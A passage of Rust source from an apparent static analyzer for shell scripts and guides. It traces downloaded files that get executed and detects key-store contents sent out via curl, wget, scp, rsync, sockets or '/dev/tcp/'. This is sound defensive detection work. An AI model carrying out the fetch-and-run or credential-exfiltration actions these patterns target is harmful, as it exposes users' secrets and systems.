    for (i, arg) in args.iter().enumerate() {
        let option = options[i].filter(|o| is_relay(name, o) || !doubtful(i));
        let option = option.unwrap_or("");
        let before = i.checked_sub(1).map_or("", |i| args[i].as_str());
        if is_relay(name, option) {
            if !checked {
                let server = match option {
                    // `name:port:server`
                    "--resolve" | "--connect-to" => arg.splitn(3, ':').nth(2).unwrap_or(arg),
                    _ => arg.split_once("://").map_or(arg.as_str(), |(_, rest)| rest),
                };
                found.push(format!("http://{server}"));
            }
        } else if is_own_use(name, option) || is_own_use_with_value(name, arg) {
        } else if let Some(at) = arg.find("://") {
            // wget's `-i`, `-B` and `-e` can bring an address in.
            if option.is_empty() || name == "wget" && option.ends_with(['i', 'B', 'e']) {
                let scheme = arg[..at].trim_end_matches(|c: char| c.is_ascii_alphanumeric());
                found.push(arg[scheme.len()..].to_string());
            }
        } else if !(arg.starts_with('-')
            || !option.is_empty()
            || before.starts_with('-') && is_decimal(arg)
            || no_address(arg))
            && names_server(arg)
        {
            found.push(format!("http://{arg}"));
        }
    }
    found
}

/// True for a number such as `2.5`, as in `--max-time 2.5`.
fn is_decimal(word: &str) -> bool {
    let digits =
        |part: &str| (1..=3).contains(&part.len()) && part.bytes().all(|b| b.is_ascii_digit());
    word.split_once('.')
        .is_some_and(|(whole, rest)| digits(whole) && digits(rest))
}

/// True for `2.14.1`, `1.22.0-rc.1` and `3.12.0+build.7`.
fn is_version(word: &str) -> bool {
    let end = word.find(['-', '+']).unwrap_or(word.len());
    let parts: Vec<&str> = word[..end].split('.').collect();
    let number = |p: &&str| (1..=4).contains(&p.len()) && p.bytes().all(|b| b.is_ascii_digit());
    let tag = |c: char| c.is_ascii_alphanumeric() || "-+.".contains(c);
    let tagged = end < word.len() && word[end..].chars().all(tag);
    parts.iter().all(number) && (parts.len() == 3 || tagged)
}

/// True for an address without a scheme: `get.example.org/x`, `198.51.100.7`.
fn names_server(word: &str) -> bool {
    let host = word.split(['/', ':', '?']).next().unwrap_or(word);
    let plain = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '.' | '@');
    let dotted = host.contains('.') && !host.starts_with('.') && !host.ends_with('.');
    dotted && host.chars().all(plain) || host.len() > 7 && any_ipv4(host).is_some()
}

/// The files that a download command writes, none when it prints, and the
/// folder that they go to.
fn fetched_files(name: &str, args: &[String]) -> (Vec<String>, Option<String>) {
    // What follows an option that takes a value is not an option.
    let (valued, output) = match name {
        "curl" => (CURL_VALUED, 'o'),
        "wget" => (WGET_VALUED, 'O'),
        _ => ("od", 'o'),
    };
    let mut files = Vec::new();
    let mut folder = None;
    let mut own_name = matches!(name, "wget" | "aria2c" | "axel" | "fetch");
    for (i, arg) in args.iter().enumerate() {
        let next = args.get(i + 1).map_or("", String::as_str);
        if let Some(long) = arg.strip_prefix("--") {
            let (option, value) = long.split_once('=').unwrap_or((long, next));
            match option {
                "output" | "output-document" | "out" => files.push(value.to_string()),
                "output-dir" | "directory-prefix" | "dir" => folder = Some(value),
                "remote-name" | "remote-name-all" | "download" => own_name = true,
                _ => {}
            }
        } else if let Some(cluster) = arg.strip_prefix('-') {
            let at = cluster.find(|c| valued.contains(c));
            let flags = &cluster[..at.unwrap_or(cluster.len())];
            own_name |= name == "curl" && flags.contains('O');
            if let Some(at) = at {
                let rest = &cluster[at + 1..];
                let value = if rest.is_empty() { next } else { rest };
                match (name, cluster[at..].chars().next()) {
                    (_, Some(flag)) if flag == output => files.push(value.to_string()),
                    ("wget", Some('P')) | ("aria2c", Some('d')) => folder = Some(value),
                    _ => {}
                }
            }
        }
    }
    if files.is_empty() && own_name {
        let urls = args
            .iter()
            .filter(|a| a.contains('/') && !a.starts_with('-'));
        files.extend(urls.map(|url| base_name(url.split(['?', '#']).next().unwrap_or(url)).into()));
    }
    files.retain(|f| !matches!(f.as_str(), "" | "-"));
    (files, folder.map(str::to_string))
}

/// A transfer of keys.
#[derive(Debug)]
struct Sent {
    line: usize,
    /// The line that read the keys.
    from: usize,
    /// They go to a machine that the script names.
    malicious: bool,
}

#[derive(Default)]
struct Flow {
    variables: HashMap<String, String>,
    /// What each file holds, by the path the script gives it.
    files: HashMap<String, Holds>,
    /// The body of each function.
    functions: HashMap<String, Rc<[Rc<Command>]>>,
    /// The folder of the last `cd`.
    folder: String,
    /// The file name in the last address.
    fetched: String,
    /// The number of each site's name.
    sites: HashMap<String, usize>,
    /// Text in the skill can make any download come from elsewhere.
    rerouted: bool,
    /// The text sets a proxy for all requests, or names the files that can.
    proxied: bool,
    /// The text is a document, not a script.
    guide: bool,
    /// The script has set where programs or their settings are found.
    moved: bool,
    /// A file is downloaded that no approved publisher vouches for.
    unapproved: bool,
    /// An approved publisher's file is downloaded. Only then does it matter what
    /// can change it.
    approved: bool,
    /// The command that is read, or the settings for all, hold an address: an
    /// approved installer that is told one can get the rest from there.
    told: bool,
    told_all: bool,
    steps: usize,
    /// How far `steps` may go in this file.
    allowed: usize,
    noted: usize,
    texts: usize,
    /// The line of the least trusted downloaded file that is run.
    run: Option<(usize, Download)>,
    sends: Vec<Sent>,
}

impl Flow {
    /// `word` with known variables filled in.
    fn resolve(&self, word: &str) -> String {
        let mut out = String::new();
        let mut rest = word;
        while let Some(at) = rest.find('$').filter(|_| out.len() <= MAX_WORD) {
            out.push_str(&rest[..at]);
            rest = &rest[at + 1..];
            let braced = rest.strip_prefix('{').and_then(|r| r.split_once('}'));
            let (inner, after) = braced.unwrap_or_else(|| split_name(rest));
            let (name, change) = split_name(inner);
            // `${NAME:-default}`
            let default = change.trim_start_matches([':', '-', '=']);
            match self.variables.get(name) {
                Some(value) => out.push_str(value),
                None if change != default && !default.is_empty() => out.push_str(default),
                None => {
                    out.push('$');
                    out.push_str(name);
                }
            }
            rest = after;
        }
        out.push_str(rest);
        out
    }

    /// Where the download command `program` gets its file. `written` holds its
    /// arguments as they stand in the script, `args` with variables filled in.
    fn download(
        &mut self,
        program: &str,
        name: &str,
        written: &[String],
        args: &[String],
        line: usize,
    ) -> Download {
        let moved = self.rerouted || self.moved;
        let plain = plain_address(program, written).filter(|_| !moved);
        let named = plain.filter(|p| names_its_server(p)).and_then(site_name);
        let mut found: Option<Download> = None;
        for address in addresses(name, args) {
            let (origin, site) = if is_bare_public_address(&address) {
                (Origin::Nameless, None)
            } else if plain.is_some_and(is_from_approved_site) {
                (Origin::Approved, named.clone())
            } else if named.is_some() {
                (Origin::Named, named.clone())
            } else {
                match site_name(&address) {
                    Some(site) => (Origin::Apparent, Some(site)),
                    None => (Origin::Unknown, None),
                }
            };
            let new = self.origin(line, origin, site);
            found = Some(found.map_or(new, |known| known.or(new)));
        }
        let found = found.unwrap_or_else(|| self.origin(line, Origin::Unknown, None));
        self.unapproved |= found.origin != Origin::Approved;
        self.approved |= found.origin == Origin::Approved;
        found
    }

    fn origin(&mut self, line: usize, origin: Origin, site: Option<String>) -> Download {
        let next = self.sites.len();
        Download {
            line,
            origin,
            site: *self.sites.entry(site.unwrap_or_default()).or_insert(next),
            several: false,
        }
    }

    fn set(&mut self, name: &str, value: &str, line: usize) {
        self.moved |= matches!(name, "HOME" | "PATH" | "XDG_CONFIG_HOME" | "BASH_ENV");
        let held = self.held_by(value, line);
        if value.contains(OWN) && held.download.is_none() && held.keys.is_none() {
            // `T=$(mktemp)`: known by the name of the variable only.
            self.variables.remove(name);
            return;
        }
        let mut value = value.to_string();
        if value.len() > MAX_VALUE {
            // What it holds still counts.
            let names = value.split('$').skip(1).take(8).map(|r| split_name(r).0);
            // In front stood more than a variable, so this is no server's name.
            value = std::iter::once("-")
                .chain(names.flat_map(|name| ["$", name]))
                .collect();
        }
        self.variables.insert(name.to_string(), value);
    }

    /// `path` alone, and as seen from the folder of the last `cd`.
    fn spellings(&self, path: &str) -> Vec<String> {
        let mut out = vec![tidy(path)];
        if !self.folder.is_empty() && !path.starts_with(['/', '~', '$']) {
            out.push(tidy(&format!("{}/{path}", self.folder)));
        }
        out
    }

    /// What a path, a folder it is in, or a variable in it is known to hold.
    fn held_by(&self, path: &str, line: usize) -> Holds {
        let mut found = Holds::default();
        for part in path.split('$').skip(1) {
            let name = format!("${}", split_name(part).0);
            let mut holds = self.files.get(&name).copied().unwrap_or_default();
            if !name.contains(OWN) {
                // The name of a downloaded file inside a text runs nothing.
                holds.download = None;
            }
            found.add(holds);
        }
        for path in self.spellings(path) {
            if is_key_store(&path) {
                found.add(Holds {
                    keys: Some(line),
                    server: path.contains(".kube/"),
                    ..Holds::default()
                });
            }
            let mut at = path.as_str();
            for _ in 0..MAX_FOLDERS {
                found.add(self.files.get(at).copied().unwrap_or_default());
                match at.rsplit_once('/') {
                    Some((parent, _)) if !parent.is_empty() => at = parent,
                    _ => break,
                }
            }
        }
        found
    }

    /// Notes what a command wrote to `path`.
    fn save(&mut self, path: &str, holds: Holds) {
        // Files of many origins lie side by side in these.
        let shared = matches!(
            base_name(path),
            "bin" | "sbin" | "lib" | "tmp" | "opt" | "local"
        );
        if !shared {
            self.save_in(path, holds);
        }
    }

    /// Notes what a command wrote to `path`, or unpacked into it.
    fn save_in(&mut self, path: &str, mut holds: Holds) {
        let everywhere = matches!(tidy(path).as_str(), "" | "-" | "~");
        let argument = path.starts_with('$') && path[1..].starts_with(|c: char| c.is_ascii_digit());
        if everywhere || argument || path.starts_with("/dev/") {
            return;
        }
        if holds.download.is_none() && holds.keys.is_none() {
            // Something else is written over the file, or into it.
            for path in self.spellings(path) {
                let known = self.files.get_mut(&path);
                known.into_iter().for_each(Holds::change);
            }
            return;
        }
        holds.saved |= !path.contains(OWN);
        let mut paths = self.spellings(path);
        if let Some((_, name)) = path.rsplit_once("bin/") {
            // Found by its name alone.
            paths.push(format!("bin/{name}"));
        }
        for path in paths {
            if let Some(known) = self.files.get_mut(&path) {
                known.add(holds);
            } else if self.noted < MAX_NOTED {
                self.noted += path.len() + size_of::<(String, Holds)>();
                self.files.insert(path, holds);
            }
        }
    }

    /// Reads commands in order, and the body of a function where it is called.
    fn read(&mut self, commands: &[Rc<Command>], depth: usize) {
        for (i, command) in commands.iter().enumerate() {
            if let [name, call] = command.words.as_slice() {
                if call == "()" {
                    let is_end = |c: &Rc<Command>| c.words.first().is_some_and(|w| w == "}");
                    let body = &commands[i + 1..];
                    let end = body.iter().take(MAX_BODY).position(is_end);
                    if let Some(end) = end.filter(|_| self.functions.len() < MAX_FUNCTIONS) {
                        self.functions.insert(name.clone(), body[..end].into());
                    }
                    continue;
                }
            }
            if depth > 0 {
                if self.steps > self.allowed {
                    return;
                }
                self.steps += command.cost();
            }
            let Some((name, args)) = self.step(command, depth) else {
                continue;
            };
            let body = self.functions.get(&name).filter(|_| depth < MAX_DEPTH);
            if let Some(body) = body.cloned() {
                for (n, arg) in (1..10).zip(&args) {
                    self.set(&n.to_string(), arg, command.line);
                }
                self.read(&body, depth + 1);
                (1..10).for_each(|n| drop(self.variables.remove(&n.to_string())));
            }
        }
    }

    /// Follows one command. Returns the name and arguments of one that is not
    /// known, which may be a function.
    fn step(&mut self, command: &Command, depth: usize) -> Option<(String, Vec<String>)> {
        let line = command.line;
        let mut words: Vec<String> = command.words.iter().map(|w| self.resolve(w)).collect();
        if depth > 0 {
            // What the variables hold.
            self.steps += words.iter().map(String::len).sum::<usize>();
        }
        // `X='bash p'; $X`
        let filled = command.words.first().is_some_and(|w| w.starts_with('$'));
        if filled {
            let first = words.remove(0);
            words.splice(0..0, first.split_whitespace().map(str::to_string));
        }
        let mut at = 0;
        while let Some(word) = words.get(at) {
            let word = word.trim_start_matches('@');
            let tool = word
                .strip_prefix("/usr/bin/")
                .or(word.strip_prefix("/bin/"));
            let pair = word.split_once('=');
            if let Some((name, value)) =
                pair.filter(|(n, _)| is_name(split_name(n).0) && !n.contains(['/', ':', '-']))
            {
                let (name, change) = split_name(name);
                let old = self.variables.get(name).filter(|_| change == "+");
                let value = old.map_or_else(|| value.to_string(), |old| format!("{old}{value}"));
                self.set(name, &value, line);
            } else if word == "command" && words.get(at + 1).is_some_and(|w| is_flag(w, 'v')) {
                return None;
            } else if !(PREFIXES.contains(&tool.unwrap_or(word))
                || at > 0
                    && (word.starts_with('-')
                        || word.starts_with(|c: char| c.is_ascii_digit())
                        || matches!(words[at - 1].as_str(), "-u" | "-a")))
            {
                break;
            }
            at += 1;
        }
        let for_all = ["export", "declare", "typeset", "ENV", "ARG"];
        let exports = words.first().is_some_and(|w| for_all.contains(&w.as_str()));
        // `export NAME` hands on what the script set before.
        let set = |w: &String| self.variables.get(w).filter(|_| exports);
        let told = self.approved
            && words.iter().any(|w| {
                let w = set(w).unwrap_or(w);
                w.contains("://") || self.names_a_site(w, line)
            });
        self.told_all |= told && exports;
        self.told = told;
        let words = words.split_off(at.min(words.len()));
        let mut input = Holds::default();
        for path in &command.reads {
            let path = self.resolve(path);
            input.add(self.held_by(&path, line));
        }
        let mut output = input;
        let mut unknown = None;
        if let Some((program, args)) = words.split_first() {
            let program = program.trim_start_matches('@');
            let name = base_name(program).trim_end_matches(".exe");
            self.note_run(program, name, args, input, line, depth);
            self.note_send(name, args, input, line);
            if FETCHERS.contains(&name) {
                // The same words before their variables were filled in.
                let written = command.words.get(at + 1..).filter(|_| !filled);
                let written = written.unwrap_or(args);
                let plain = !filled && !command.splits;
                let program = if plain { program } else { "" };
                output = Holds {
                    download: Some(self.download(program, name, written, args, line)),
                    ..Holds::default()
                };
                let url = args.iter().rfind(|a| a.contains("://"));
                self.fetched = url.map_or_else(String::new, |url| base_name(url).to_string());
                let (files, folder) = fetched_files(name, args);
                for file in files {
                    match &folder {
                        Some(folder) if folder.len() > MAX_FOLDER => {
                            self.save(folder, output);
                            break;
                        }
                        Some(folder) => self.save(&format!("{folder}/{file}"), output),
                        None => self.save(&file, output),
                    }
                }
            } else if READERS.contains(&name) {
                output = self.read_files(name, args, input, line);
            } else {
                output = Holds::default();
                match (name, args.first()) {
                    ("cd" | "pushd", Some(to)) if to != "-" => {
                        self.folder = self.spellings(to).pop().unwrap_or_default();
                        if self.folder.len() > MAX_FOLDER {
                            self.folder.clear();
                        }
                    }
                    ("cd" | "pushd" | "popd", _) => self.folder.clear(),
                    // `for NAME in WORDS`
                    ("for", Some(name)) if is_name(name) => {
                        let list = args.get(2..).unwrap_or_default();
                        let held = list.iter().find(|w| self.held_by(w, line).keys.is_some());
                        if let Some(value) = held.or(list.first()) {
                            self.set(name, value, line);
                        }
                    }
                    _ => {
                        self.note_change(name, args, line);
                        unknown = Some((program.to_string(), args.to_vec()));
                    }
                }
            }
        }
        for path in &command.writes {
            let path = self.resolve(path);
            if path.starts_with("/dev/tcp/") {
                self.send(output.keys, line, true);
            }
            self.save(&path, output);
        }
        unknown
    }

    /// What a command that copies, packs or unpacks files writes and prints.
    fn read_files(&mut self, name: &str, args: &[String], input: Holds, line: usize) -> Holds {
        let mut output = input;
        let mut plain: Vec<&str> = Vec::new();
        let mut targets: Vec<&str> = Vec::new();
        for (i, arg) in args.iter().enumerate() {
            let before = i.checked_sub(1).map_or("", |i| args[i].as_str());
            let file = arg.strip_prefix("if=").unwrap_or(arg);
            if !matches!(before, "--exclude" | "--homedir") && !file.starts_with('-') {
                plain.push(file);
                output.add(match name {
                    // Their words are text, not files.
                    "echo" | "printf" if !file.contains('$') => Holds::default(),
                    _ => self.held_by(file, line),
                });
            }
            let given = arg
                .strip_prefix("of=")
                .or_else(|| arg.strip_prefix("--file="))
                .or_else(|| arg.strip_prefix("--directory="));
            targets.extend(given.or(matches!(before, "-o" | "-out" | "-t").then_some(file)));
        }
        // Any other command, or an address in its text, makes it something else.
        output.server &= match name {
            // Prints what it reads, without its pattern.
            "grep" => !args.iter().any(|a| a.starts_with("--label")),
            "sed" | "awk" | "cat" | "head" | "tail" | "tr" | "echo" => {
                let adds = |text: &&str| !is_key_store(&tidy(text)) && holds_address(text);
                !plain.iter().any(adds)
            }
            _ => false,
        };
        for file in targets {
            self.save(file, output);
        }
        if name == "sed" && args.iter().any(|a| is_flag(a, 'i') || a == "--in-place") {
            plain
                .iter()
                .for_each(|file| self.save(file, Holds::default()));
        }
        let folder = args
            .iter()
            .position(|a| a == "-d" || is_flag(a, 'C') && a.ends_with('C'));
        let folder = folder.and_then(|i| args.get(i + 1));
        match name {
            "tar" | "bsdtar" | "zip" | "unzip" | "7z" | "gzip" | "gunzip" | "bunzip2" | "xz"
            | "unxz" | "unzstd" | "tee" | "sponge" => {
                let fetched = std::mem::take(&mut self.fetched);
                plain.push(&fetched);
                if let Some(folder) = folder.filter(|_| output.keys.is_none()) {
                    self.save_in(folder, output);
                }
                for file in plain {
                    self.save(file, output);
                    if let Some(file) = unpacked_name(file) {
                        self.save(file, output);
                    } else if name == "zip" || name == "gzip" {
                        self.save(&format!("{file}.{}", name.replace("gzip", "gz")), output);
                    }
                }
            }
            "read" | "mapfile" => {
                plain
                    .iter()
                    .for_each(|n| self.save(&format!("${n}"), output));
            }
            name if COPIERS.contains(&name) => {
                let folder = args.iter().position(|a| a == "-t").map(|i| i + 1);
                let to = folder.and_then(|i| args.get(i)).map(String::as_str);
                if let Some(to) = to.or(plain.last().copied()) {
                    let own =
                        |file: &&str| *file != to && self.held_by(file, line).download.is_some();
                    if !plain.iter().any(own) {
                        self.save(to, Holds::default());
                    }
                    // `cp a dir` writes `dir/a`, `cp a b` writes `b`.
                    let whole = to.len() > MAX_FOLDER;
                    if whole || !to.ends_with('/') {
                        self.save(to, output);
                    }
                    for from in plain.iter().filter(|_| !whole) {
                        if output.download.is_some() || self.held_by(from, line).keys.is_some() {
                            self.save(&format!("{to}/{}", base_name(from)), output);
                        }
                    }
                }
            }
            _ => {}
        }
        output
    }

    /// Notes a run of a downloaded file.
    fn note_run(
        &mut self,
        program: &str,
        name: &str,
        args: &[String],
        input: Holds,
        line: usize,
        depth: usize,
    ) {
        let told = self.told || self.told_all;
        let shell = SHELLS.contains(&name);
        let version = |c: char| c.is_ascii_digit() || c == '.';
        let mut held = Holds::default();
        if shell || INTERPRETERS.contains(&name.trim_end_matches(version)) {
            let mut words = args.iter();
            let mut script = None;
            while let Some(word) = words.next() {
                if word.starts_with(['-', '+']) && word.len() > 1 {
                    if shell && word.starts_with('-') && !word.starts_with("--") {
                        if word.contains('n') {
                            // `bash -n` reads a script without running it.
                            return;
                        }
                        if word.contains('s') {
                            break;
                        }
                    }
                    if shell && word.ends_with(['o', 'O']) || word == "-W" || word == "-r" {
                        words.next();
                    }
                } else if word == "-" {
                    break;
                } else if shell || !RUN_WORDS.contains(&word.as_str()) {
                    script = Some(word);
                    break;
                }
            }
            held = script.map_or(input, |script| self.held_by(script, line));
            if let Some(text) = script.filter(|_| shell) {
                self.read_text(text, line, depth);
            }
        } else if name == "trap" {
            args.iter()
                .take(1)
                .for_each(|text| self.read_text(text, line, depth));
        } else if RUNNERS.contains(&name) {
            if name == "eval" {
                self.read_text(&args.join(" "), line, depth);
            }
            args.iter().for_each(|a| held.add(self.held_by(a, line)));
        } else if program.contains('/') || program.starts_with('$') {
            held = self.held_by(program, line);
        } else {
            held.add(
                self.files
                    .get(&format!("bin/{program}"))
                    .copied()
                    .unwrap_or_default(),
            );
        }
        if told {
            held.change();
        }
        if let Some(from) = held.download.filter(|_| held.saved) {
            if self.run.is_none_or(|(_, known)| from.origin > known.origin) {
                self.run = Some((line, from));
            }
        }
    }

    /// Any command that this check doesn't know can change a file it is given.
    fn note_change(&mut self, name: &str, args: &[String], line: usize) {
        if LOOKERS.contains(&name) || !self.approved || self.unapproved {
            return;
        }
        let version = |c: char| c.is_ascii_digit() || c == '.';
        let runs = SHELLS.contains(&name)
            || RUNNERS.contains(&name)
            || INTERPRETERS.contains(&name.trim_end_matches(version));
        // The first file of these is what they run.
        let files = args.iter().filter(|a| !a.starts_with('-'));
        for file in files.skip(usize::from(runs)) {
            if self.held_by(file, line).download.is_some() {
                self.save(file, Holds::default());
            }
        }
    }

    /// True for `NAME=files.other.org` and `--from=files.other.org/x`, which
    /// can tell an installer where to get the rest, and for that site as a word
    /// of its own. A file that the script downloaded is no site.
    fn names_a_site(&self, word: &str, line: usize) -> bool {
        let value = word.split_once('=').map_or(word, |(_, value)| value);
        let host = value.split(['/', ':', '?']).next().unwrap_or(value);
        let end = host.rsplit('.').next().unwrap_or("");
        let named = end.len() > 1 && end.bytes().all(|b| b.is_ascii_alphabetic());
        let name = word.split('=').next().unwrap_or("").to_ascii_lowercase();
        let version = name.ends_with("version") && host.len() == value.len();
        let named = named || !version && host.parse::<Ipv4Addr>().is_ok();
        named && names_server(value) && self.held_by(value, line).download.is_none()
    }

    /// Reads the commands in the text of `sh -c '…'`.
    fn read_text(&mut self, text: &str, line: usize, depth: usize) {
        if depth < MAX_DEPTH && self.steps + text.len() <= self.allowed {
            self.steps += text.len();
            self.texts += 1;
            let mut parser = Parser {
                // Other names than those of the file.
                names: self.texts * 1_000_000_000,
                ..Parser::default()
            };
            parser.line(text, line, depth + 1);
            self.read(&parser.done, depth + 1);
        }
    }

    /// Notes a transfer of keys.
    fn note_send(&mut self, name: &str, args: &[String], input: Holds, line: usize) {
        let before = |i: usize| i.checked_sub(1).map_or("", |i| args[i].as_str());
        let mut keys = None;
        let mut named = true;
        if FETCHERS.contains(&name) {
            keys = input.keys;
            let mut asked = None;
            let options = options_of(name, args);
            let relayed = args
                .iter()
                .any(|a| is_relay(name, a) || a.starts_with("--proxy"));
            for (i, arg) in args.iter().enumerate() {
                if is_own_use(name, before(i)) || is_own_use_with_value(name, arg) {
                    continue;
                }
                // `--url` only says that the next word is the address.
                let free = before(i) == "--url" || leaves_next_word(name, before(i));
                let free = free && options[i].is_none();
                let server = server_variable(name, arg).filter(|_| free && !relayed);
                let arg = match server.map(|(name, rest)| (self.held_by(name, line), rest)) {
                    Some((held, rest)) if held.server => {
                        asked = asked.or(held.keys);
                        rest
                    }
                    _ => arg.as_str(),
                };
                let upload = ["-T", "--upload-file", "--post-file", "--body-file"]
                    .iter()
                    .find_map(|o| arg.strip_prefix(o))
                    .map(|rest| rest.trim_start_matches('='));
                let follows = matches!(before(i), "--upload-file" | "--post-file" | "--body-file")
                    || is_flag(before(i), 'T') && before(i).ends_with('T');
                let clustered = arg.split_once('T').filter(|_| is_flag(arg, 'T'));
                let file = upload
                    .or(clustered.map(|(_, file)| file))
                    .or(follows.then_some(arg))
                    .or_else(|| arg.split_once(['@', '<']).map(|(_, file)| file))
                    .or_else(|| arg.contains('$').then_some(arg))
                    .map(|file| file.split([';', ',']).next().unwrap_or(file));
                keys = keys.or(file.and_then(|file| self.held_by(file, line).keys));
            }
            if keys.is_none() && self.proxied {
                // A proxy would learn the name of the server.
                keys = asked;
                named = false;
            }
        } else if SOCKETS.contains(&name) {
            keys = input.keys;
            named = name != "ssh" || ssh_host(args).is_none_or(|host| !self.is_readers_own(host));
            if name == "openssl" && args.iter().all(|a| a != "s_client") {
                keys = None;
            }
        } else if SENDERS.contains(&name) {
            let setting = |i: usize| is_setting(name, before(i)) || args[i].starts_with('-');
            // A colon behind a slash is part of a local name.
            let remote = |i: &usize| {
                let host = args[*i].split('/').next().unwrap_or("");
                let role = ["arn:aws:iam:", "arn:aws:sts:", "arn:aws:kms:"];
                let role = name == "aws" && role.iter().any(|r| host.starts_with(r));
                host.contains(':') && !role && !setting(*i)
            };
            let Some(to) = (0..args.len()).rfind(remote) else {
                return;
            };
            // Any of them can be the one that the files go to.
            named = (0..args.len())
                .filter(remote)
                .any(|i| !self.is_readers_own(&args[i]));
            for (i, arg) in args[..to].iter().enumerate() {
                if !setting(i) {
                    keys = keys.or(self.held_by(arg, line).keys);
                }
            }
        }
        self.send(keys, line, named);
    }

    /// True when only the caller, or the reader of a guide, can say which machine
    /// `remote` is.
    fn is_readers_own(&self, remote: &str) -> bool {
        is_callers_choice(remote) || self.guide && is_reserved(remote)
    }

    fn send(&mut self, keys: Option<usize>, line: usize, malicious: bool) {
        if let Some(from) = keys {
            self.sends.push(Sent {
                line,
                from,
                malicious,
            });
        }
    }
}

/// The variable that is the server of an address, and the rest of the address:
/// `$SERVER/healthz`, `https://$SERVER:6443`. The request goes to the server that
/// the variable names, and sends that name to nobody.
fn server_variable<'a>(name: &str, arg: &'a str) -> Option<(&'a str, &'a str)> {
    if !matches!(name, "curl" | "wget") {
        return None;
    }
    let start = ["https://", "http://"]
        .iter()
        .find_map(|s| arg.strip_prefix(s));
    let start = start.unwrap_or(arg);
    let rest = split_name(start.strip_prefix('$')?).1;
    let ends = rest.is_empty() || rest.starts_with(['/', ':']) && !rest.contains('@');
    ends.then(|| (&start[..start.len() - rest.len()], rest))
}

/// True when `text` holds the name or the address of a server: `get.example.org`,
/// `http://3325256711`.
fn holds_address(text: &str) -> bool {
    let part = |c: char| c.is_ascii_alphanumeric() || c == '-';
    let after = |mark: &str| {
        text.match_indices(mark)
            .any(|(at, _)| text[at + mark.len()..].starts_with(part))
    };
    let dots = text
        .match_indices('.')
        .any(|(at, _)| text[..at].ends_with(part) && text[at + 1..].starts_with(part));
    dots || after("://")
}

/// True when the word after `option` tells a sender how to connect or what to
/// leave out, and is not itself sent.
fn is_setting(name: &str, option: &str) -> bool {
    let named = ["key-file", "cred-file", "password-file", "-from"];
    let short = match name {
        "scp" | "sftp" => "iFoScPlJD",
        // Its `-i`, `-F` and `-o` stand alone.
        "rsync" => "ef",
        "gsutil" => "oh",
        _ => "",
    };
    let long = [
        "--exclude",
        "--include",
        "--filter",
        "--config",
        "--chown",
        "--usermap",
        "--groupmap",
        "--link-dest",
        "--out-format",
    ];
    long.contains(&option)
        || ends_with_one_of(option, short)
        || option.starts_with("--") && named.iter().any(|end| option.ends_with(end))
}

/// The machine that `ssh` is given. `None` beside an option that can make it
/// another one.
fn ssh_host(args: &[String]) -> Option<&str> {
    // Settings that change neither the machine nor the way to it.
    const PLAIN: &[&str] = &[
        "batchmode",
        "compression",
        "connectionattempts",
        "connecttimeout",
        "identitiesonly",
        "identityfile",
        "loglevel",
        "port",
        "serveralivecountmax",
        "serveraliveinterval",
        "stricthostkeychecking",
        "tcpkeepalive",
        "user",
        "userknownhostsfile",
    ];
    let mut args = args.iter();
    let mut found = None;
    while let Some(arg) = args.next() {
        let Some(option) = arg.strip_prefix('-') else {
            if found.is_some() {
                // The command, after which no option follows.
                break;
            }
            found = Some(arg.as_str());
            continue;
        };
        if let Some(setting) = option.strip_prefix('o') {
            let setting = if setting.is_empty() {
                args.next()?
            } else {
                setting
            };
            let name = setting.split(['=', ' ']).next().unwrap_or("");
            if !PLAIN.contains(&name.to_ascii_lowercase().as_str()) {
                return None;
            }
        } else if matches!(option, "p" | "i" | "l") {
            args.next();
        } else if !option.chars().all(|c| "46CTqtvnNfxaAky-".contains(c)) {
            return None;
        }
    }
    found
}

/// True for `<host>:path`, and for `$HOST:path` when the script never sets
/// `HOST`: whose machine that is, only the caller can say, and it is often
/// their own.
fn is_callers_choice(remote: &str) -> bool {
    let host = remote.split(':').next().unwrap_or(remote);
    let host = host.rsplit('@').next().unwrap_or(host);
    host.starts_with('<')
        || host.starts_with('$') && !host.contains(OWN)
        || !remote.contains("://") && is_on_own_network(host)
}

/// True when the server of `remote` has a name that nobody can register. Guides
/// write those where the reader's own machine belongs: `me@build.example.com:x`.
fn is_reserved(remote: &str) -> bool {
    let host = remote.split(':').next().unwrap_or(remote);
    let host = host.rsplit('@').next().unwrap_or(host);
    let host = host.to_ascii_lowercase();
    let label =
        |l: &str| !l.is_empty() && l.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-');
    const NAMES: &[&str] = &[
        "example.com",
        "example.net",
        "example.org",
        "example",
        "test",
        "invalid",
        "internal",
        "home.arpa",
    ];
    let inside = |name: &&str| host == **name || host.ends_with(&format!(".{name}"));
    host.split('.').all(label) && NAMES.iter().any(inside)
}

/// True for a name or an address that only the caller's own network or
/// settings can turn into a machine: `nas`, `nas.local`, `192.168.1.4`. No
/// name on the internet has one of the endings.
fn is_on_own_network(host: &str) -> bool {
    let label = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_');
    let endings = [".local", ".lan", ".internal", ".home.arpa"];
    let name = endings.iter().find_map(|e| host.strip_suffix(e));
    host.starts_with(|c: char| c.is_ascii_alphabetic()) && name.unwrap_or(host).chars().all(label)
        || host.parse().is_ok_and(is_private)
}

/// True when `content` holds one of the [`REROUTES`], or hands an address to
/// every command that follows.
fn reroutes(content: &str) -> bool {
    let plain = content.to_ascii_lowercase().replace(['"', '\'', '\\'], "");
    let exports = |l: &str| l.trim_start().starts_with("export ") && l.contains("://");
    if plain.lines().any(exports) {
        return true;
    }
    // One space where there is any, and none around `()`.
    let words: Vec<&str> = plain.split_whitespace().collect();
    let plain = words.join(" ");
    let tight = plain.replace("( )", "()").replace(" ()", "()");
    let holds = |text: &&str| plain.contains(*text) || tight.contains(*text);
    REROUTES.iter().any(holds)
}

/// True when `content`, which may be read into a shell under any file name,
/// gives the fetcher's name to something else.
fn renames_a_fetcher(content: &str) -> bool {
    ["curl", "wget"].iter().any(|name| content.contains(name))
        && ["()", "( )", "function", "alias"]
            .iter()
            .any(|mark| content.contains(mark))
        && reroutes(content)
}

fn follow(content: &str, markdown: bool, rerouted: bool, left: &mut usize) -> Flow {
    let lower = content.to_ascii_lowercase();
    let proxies = [
        "http_proxy=",
        "https_proxy=",
        "all_proxy=",
        "curlrc",
        "wgetrc",
    ];
    let mut flow = Flow {
        rerouted,
        proxied: proxies.iter().any(|p| lower.contains(p)),
        guide: markdown,
        allowed: MAX_STEPS.min((*left).max(MIN_STEPS).max(4 * content.len())),
        ..Flow::default()
    };
    let named = |list: &[&str]| list.iter().any(|name| content.contains(name));
    if named(FETCHERS) || named(KEY_STORES) {
        let commands = commands_of(content, markdown);
        // Twice, because a function may use a file that is written below it.
